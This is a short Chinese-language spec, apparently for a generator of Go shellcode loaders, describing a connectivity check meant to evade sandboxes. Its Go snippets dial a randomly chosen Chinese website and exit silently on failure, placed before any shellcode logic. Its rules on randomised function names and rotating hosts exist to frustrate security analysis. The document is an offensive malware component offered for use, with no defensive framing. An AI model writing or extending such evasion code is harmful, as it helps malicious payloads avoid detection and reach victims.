# 联网检测

生成的 Go 源码中，shellcode 加载前必须先检测互联网连通性。连接失败或超时则静默退出。

---

## 实现方式

使用 Go 标准库 `net.DialTimeout` 尝试 TCP 连接公网目标，简单可靠：

```go
func checkNet() {
    conn, err := net.DialTimeout("tcp", "www.baidu.com:80", 5*time.Second)
    if err != nil {
        os.Exit(0)
    }
    conn.Close()
}
```

## 代码生成规则

1. **目标地址随机选取**（每次生成随机选一个）：
   - `www.baidu.com:80`
   - `www.qq.com:80`
   - `www.taobao.com:80`
   - `www.163.com:80`
   - `www.jd.com:80`

2. **超时时间：** 5 秒（固定，不需要太长）

3. **失败行为：** `os.Exit(0)` 静默退出，不打印任何信息

4. **函数名随机化：** 与其他代码一致，使用随机短名

5. **调用位置：** `main()` 函数最开头，在任何 shellcode 相关逻辑之前

## 需要的 import

```go
"net"
"time"
"os"
```

## 生成示例

```go
package main

import (
    "net"
    "os"
    "time"
    "syscall"
    "unsafe"
)

func xkm() {
    c, e := net.DialTimeout("tcp", "www.baidu.com:80", 5*time.Second)
    if e != nil {
        os.Exit(0)
    }
    c.Close()
}

func main() {
    xkm()
    // ... shellcode 加载逻辑
}
```

## 设计意图

沙箱和分析环境通常无法访问互联网或网络受限。这一步作为最简单的环境过滤，无需复杂的硬件检测逻辑。
